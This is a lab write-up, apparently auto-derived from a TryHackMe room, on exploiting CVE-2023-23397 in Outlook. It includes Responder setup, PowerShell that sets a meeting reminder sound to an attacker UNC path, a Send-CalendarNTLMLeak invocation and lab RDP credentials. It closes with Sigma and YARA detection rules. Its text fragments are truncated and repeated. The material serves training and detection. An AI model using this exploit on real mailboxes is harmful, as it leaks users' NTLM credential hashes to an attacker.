# Outlook NTLM Leak

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-497B2D79946787F8`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Outlook NTLM Leak.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Outlook%20NTLM%20Leak.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Leak password hashes from a user by sending them an email by abusing CVE-2023-23397.

## Concept

Summarising the steps required to exploit the vulnerability, an attacker would need to: 1. Create a malicious meeting/appointment with a custom reminder sound pointing to a UNC path on the attacker's machine. 2. Send the invite to the victim via email. 3. Wait for the reminder to trigger a connection against the attacker's machine. 4. Capture the Net-NTLMv2 hash, use authentication relaying, or profit in any other way. Steps 3 and 4 are already covered for us by Responder, but handcrafting the malicious appointment by hand is a bit tedious. Luckily, a couple of exploits are readily available for us to create and send a malicious appointment. In this task, we will look at the exploit publishe

## Objective

Reproduce the documented solution for Outlook NTLM Leak and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Introduction
- Crafting a Malicious Appointment
- Weaponizing the Vulnerability
- Weaponizing the Vulnerability (command 2)

## Tools

strings, file, john, responder

## Phases

### analysis: Introduction

Start Machine On Tuesday, March 14th, Microsoft released 83 security fixes on Patch Tuesday, including CVE-2023-23397. This critical vulnerability impacts all versions of the Outlook desktop app on any Windows system. Outlook web app (OWA) and Microsoft 365 aren't vulnerable since they do not support NTLM authentication. Unlike most exploits, this one is particularly dangerous because it is a zero-click exploit, meaning no user interaction is required to trigger it. Once an infected email arrive

**Expected:** ┌──(witty㉿kali)-[~/Downloads]
└─$ xfreerdp /v:{target_ip} /u:Administrator /p:Password321 /cert:ignore +clipboard /dynamic-resolution /drive:share,/tmp /size:85%

### analysis: Crafting a Malicious Appointment

Now that we understand how the vulnerability works let's craft a malicious email containing an appointment with the required parameters to trigger it. Setting up Responder Since we expect the victim to trigger an authentication attempt against the attacker on port 445, we will set up Responder to handle the authentication process and capture the NetNTLM hash for us. If you are unfamiliar with Responder, it will simply emulate an SMB server and capture any authentication attempt against it. To la

Documented artifact:
root@attackbox$ responder -I ens5

**Expected:** OutlookSpy is a software tool used for debugging and troubleshooting Microsoft Outlook applications. It allows developers and advanced users to explore the internal structure and properties of Outlook objects, such as messages, appointments, contacts, and folders.

With OutlookSpy, users can view and modify various properties of Outlook objects, including hidden or non-editable properties. The tool also provides access to Outlook APIs, allowing users to perform advanced operations and customize the behavior of Outlook applications.

OutlookSpy can be particularly useful for developers who are creating add-ins or custom solutions for Outlook, as it provides a way to test and debug their code in real-time. It can also be helpful for advanced users who need to diagnose and fix issues with their Outlook profiles or data.

OutlookSpy is not an official Microsoft product, but it is widely used and respected in the developer community. It is available for purchase from the creator's website,

### analysis: Weaponizing the Vulnerability

Summarising the steps required to exploit the vulnerability, an attacker would need to: 1. Create a malicious meeting/appointment with a custom reminder sound pointing to a UNC path on the attacker's machine. 2. Send the invite to the victim via email. 3. Wait for the reminder to trigger a connection against the attacker's machine. 4. Capture the Net-NTLMv2 hash, use authentication relaying, or profit in any other way. Steps 3 and 4 are already covered for us by Responder, but handcrafting the m

```bash
$Outlook = New-Object -comObject Outlook.Application
$newcal = $outlook.CreateItem('olAppointmentItem')
```

**Expected:** PS C:\Users\Administrator> cd C:\Users\Administrator\Desktop\
PS C:\Users\Administrator\Desktop> Import-Module .\CVE-2023-23397.ps1
PS C:\Users\Administrator\Desktop> Send-CalendarNTLMLeak -recipient "test@thm.loc" -remotefilepath "\\{target_ip}\foo\bar.wav" -meetingsubject "THM Meeting" -meetingbody "This is just a regular meeting invitation :)"

Application           : Microsoft.Office.Interop.Outlook.ApplicationClass
Class                 : 4
Session               : System.__ComObject
Parent                : System.__ComObject
Address               :
AddressEntry          : System.__ComObject
AutoResponse          :
DisplayType           : 0
EntryID               : 00000000812B1FA4BEA310199D6E00DD010F54020000018074006500730074004000740068006D002E006C006F00630
                        0000053004D0054005000000074006500730074004000740068006D002E006C006F0063000000
Index                 : 1
MeetingResponseStatus : 0
Name                  : test@thm.loc
Resolved              : True
Tracki

### analysis: Weaponizing the Vulnerability (command 2)

Summarising the steps required to exploit the vulnerability, an attacker would need to: 1. Create a malicious meeting/appointment with a custom reminder sound pointing to a UNC path on the attacker's machine. 2. Send the invite to the victim via email. 3. Wait for the reminder to trigger a connection against the attacker's machine. 4. Capture the Net-NTLMv2 hash, use authentication relaying, or profit in any other way. Steps 3 and 4 are already covered for us by Responder, but handcrafting the m

```bash
$newcal.Recipients.add($recipient)
$newcal.MeetingStatus = [Microsoft.Office.Interop.Outlook.OlMeetingStatus]::olMeeting
$newcal.Subject = $meetingsubject
$newcal.Location = "Virtual"
$newcal.Body = $meetingbody
$newcal.Start = get-date
$newcal.End = (get-date).AddHours(2)
```

**Expected:** PS C:\Users\Administrator> cd C:\Users\Administrator\Desktop\
PS C:\Users\Administrator\Desktop> Import-Module .\CVE-2023-23397.ps1
PS C:\Users\Administrator\Desktop> Send-CalendarNTLMLeak -recipient "test@thm.loc" -remotefilepath "\\{target_ip}\foo\bar.wav" -meetingsubject "THM Meeting" -meetingbody "This is just a regular meeting invitation :)"

Application           : Microsoft.Office.Interop.Outlook.ApplicationClass
Class                 : 4
Session               : System.__ComObject
Parent                : System.__ComObject
Address               :
AddressEntry          : System.__ComObject
AutoResponse          :
DisplayType           : 0
EntryID               : 00000000812B1FA4BEA310199D6E00DD010F54020000018074006500730074004000740068006D002E006C006F00630
                        0000053004D0054005000000074006500730074004000740068006D002E006C006F0063000000
Index                 : 1
MeetingResponseStatus : 0
Name                  : test@thm.loc
Resolved              : True
Tracki

### analysis: Weaponizing the Vulnerability (command 3)

Summarising the steps required to exploit the vulnerability, an attacker would need to: 1. Create a malicious meeting/appointment with a custom reminder sound pointing to a UNC path on the attacker's machine. 2. Send the invite to the victim via email. 3. Wait for the reminder to trigger a connection against the attacker's machine. 4. Capture the Net-NTLMv2 hash, use authentication relaying, or profit in any other way. Steps 3 and 4 are already covered for us by Responder, but handcrafting the m

```bash
$newcal.ReminderSoundFile = $remotefilepath
$newcal.ReminderOverrideDefault = 1
$newcal.ReminderSet = 1
$newcal.ReminderPlaysound = 1
```

**Expected:** PS C:\Users\Administrator> cd C:\Users\Administrator\Desktop\
PS C:\Users\Administrator\Desktop> Import-Module .\CVE-2023-23397.ps1
PS C:\Users\Administrator\Desktop> Send-CalendarNTLMLeak -recipient "test@thm.loc" -remotefilepath "\\{target_ip}\foo\bar.wav" -meetingsubject "THM Meeting" -meetingbody "This is just a regular meeting invitation :)"

Application           : Microsoft.Office.Interop.Outlook.ApplicationClass
Class                 : 4
Session               : System.__ComObject
Parent                : System.__ComObject
Address               :
AddressEntry          : System.__ComObject
AutoResponse          :
DisplayType           : 0
EntryID               : 00000000812B1FA4BEA310199D6E00DD010F54020000018074006500730074004000740068006D002E006C006F00630
                        0000053004D0054005000000074006500730074004000740068006D002E006C006F0063000000
Index                 : 1
MeetingResponseStatus : 0
Name                  : test@thm.loc
Resolved              : True
Tracki

### analysis: Detection/Mitigation

Now that we have gone through the steps to weaponize the CVE-2023-23397 attack on Outlook, let's talk about a few ways to detect this attack within the network. Each attack leaves patterns or artifacts that could help the detection team identify the threats. It all depends on the network visibility and the log sources that are being collected and providing the much important visibility. Here, we will discuss a few ways to detect this attack on the host. Sigma Rules The following Sigma rule detec

```c
title: CVE-2023-23397 Exploitation Attempt
id: 73c59189-6a6d-4b9f-a748-8f6f9bbed75c
status: experimental
description: Detects outlook initiating connection to a WebDAV or SMB share, which
  could be a sign of CVE-2023-23397 exploitation.
author: Robert Lee @quantum_cookie
date: 2023/03/16
references:
- https://www.trustedsec.com/blog/critical-outlook-vulnerability-in-depth-technical-analysis-and-recommendations-cve-2023-23397/
tags:
- attack.credential_access
- attack.initial_access
- cve.2023.23397
logsource:
  service: security
  product: windows
  definition: 'Requirements: SACLs must be enabled for "Query Value" on the registry
    keys used in this rule'
detection:
  selection:
    EventID:
    - 4656
    - 4663
    ProcessName|endswith: \OUTLOOK.EXE
    Accesses|contains: Query key value
    ObjectName|contains|all:
    - \REGISTRY\MACHINE\SYSTEM
    - Services\
    ObjectName|endswith:
    - WebClient\NetworkProvider
    - LanmanWorkstation\NetworkProvider
  condition: selection
falsepositives:
- Searchprotocolhost.exe likes to query these registry keys. To avoid false postives,
  it's better to filter out those events before they reach the SIEM
level: critical
```

### analysis: Detection/Mitigation (command 2)

Now that we have gone through the steps to weaponize the CVE-2023-23397 attack on Outlook, let's talk about a few ways to detect this attack within the network. Each attack leaves patterns or artifacts that could help the detection team identify the threats. It all depends on the network visibility and the log sources that are being collected and providing the much important visibility. Here, we will discuss a few ways to detect this attack on the host. Sigma Rules The following Sigma rule detec

```c
title: Suspicious WebDav Client Execution
id: 982e9f2d-1a85-4d5b-aea4-31f5e97c6555
status: experimental
description: 'Detects "svchost.exe" spawning "rundll32.exe" with command arguments
  like C:\windows\system32\davclnt.dll,DavSetCookie. This could be an indicator of
  exfiltration or use of WebDav to launch code (hosted on WebDav Server) or potentially
  a sign of exploitation of CVE-2023-23397

  '
references:
- https://twitter.com/aceresponder/status/1636116096506818562
- https://www.mdsec.co.uk/2023/03/exploiting-cve-2023-23397-microsoft-outlook-elevation-of-privilege-vulnerability/
- https://www.pwndefend.com/2023/03/15/the-long-game-persistent-hash-theft/
author: Nasreddine Bencherchali (Nextron Systems), Florian Roth (Nextron Systems)
date: 2023/03/16
tags:
- attack.exfiltration
- attack.t1048.003
- cve.2023.23397
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    ParentImage|endswith: \svchost.exe
    Image|endswith: \rundll32.exe
    CommandLine|contains: C:\windows\system32\davclnt.dll,DavSetCookie
    CommandLine|re: ://\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}
  filter_local_ips:
    CommandLine|contains:
    - ://10.
    - ://192.168.
    - ://172.16.
    - ://172.17.
    - ://172.18.
    - ://172.19.
    - ://172.20.
    - ://172.21.
    - ://172.22.
    - ://172.23.
    - ://172.24.
    - ://172.25.
    - ://172.26.
    - ://172.27.
    - ://172.28.
    - ://172.29.
    - ://172.30.
    - ://172.31.
    - ://127.
    - ://169.254.
  condition: selection and not 1 of filter_*
falsepositives:
- Unknown
level: high
```

### analysis: Detection/Mitigation (command 3)

Now that we have gone through the steps to weaponize the CVE-2023-23397 attack on Outlook, let's talk about a few ways to detect this attack within the network. Each attack leaves patterns or artifacts that could help the detection team identify the threats. It all depends on the network visibility and the log sources that are being collected and providing the much important visibility. Here, we will discuss a few ways to detect this attack on the host. Sigma Rules The following Sigma rule detec

```c
rule SUSP_EXPL_Msg_CVE_2023_23397_Mar23 {
   meta:
      description = "MSG file with a PidLidReminderFileParameter property, potentially exploiting CVE-2023-23397"
      author = "delivr.to, modified by Florian Roth, Nils Kuhnert, Arnim Rupp, marcin@ulikowski.pl"
      date = "2023-03-15"
      modified = "2023-03-17"
      score = 60
      reference = "https://www.mdsec.co.uk/2023/03/exploiting-cve-2023-23397-microsoft-outlook-elevation-of-privilege-vulnerability/"
      hash = "47fee24586cd2858cfff2dd7a4e76dc95eb44c8506791ccc2d59c837786eafe3"
      hash = "582442ee950d546744f2fa078adb005853a453e9c7f48c6c770e6322a888c2cf"
      hash = "6c0087a5cbccb3c776a471774d1df10fe46b0f0eb11db6a32774eb716e1b7909"
      hash = "7fb7a2394e03cc4a9186237428a87b16f6bf1b66f2724aea1ec6a56904e5bfad"
      hash = "eedae202980c05697a21a5c995d43e1905c4b25f8ca2fff0c34036bc4fd321fa"
   strings:
      /* https://interoperability.blob.core.windows.net/files/MS-OXPROPS/%5bMS-OXPROPS%5d.pdf */
      /* PSETID_Appointment */
      $psetid_app = { 02 20 06 00 00 00 00 00 C0 00 00 00 00 00 00 46 }
      /* PSETID_Meeting */
      $psetid_meeting = { 90 DA D8 6E 0B 45 1B 10 98 DA 00 AA 00 3F 13 05 }
      /* PSETID Task */
      $psetid_task = { 03 20 06 00 00 00 00 00 c0 00 00 00 00 00 00 46 }
      /* PidLidReminderFileParameter */
      $rfp = { 1F 85 00 00 }
      /* \\ UNC path prefix - wide formatted */
      $u1 = { 00 00 5C 00 5C 00 }
      /* not MSI */
      $fp_msi1 = {84 10 0C 00 00 00 00 00 C0 00 00 00 00 00 00 46}
   condition:
      uint32be(0) == 0xD0CF11E0
      and uint32be(4) == 0xA1B11AE1
      and 1 of ($psetid*)
      and $rfp
      and $u1
      and not 1 of ($fp*)
}
```

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Outlook NTLM Leak.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Outlook%20NTLM%20Leak.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
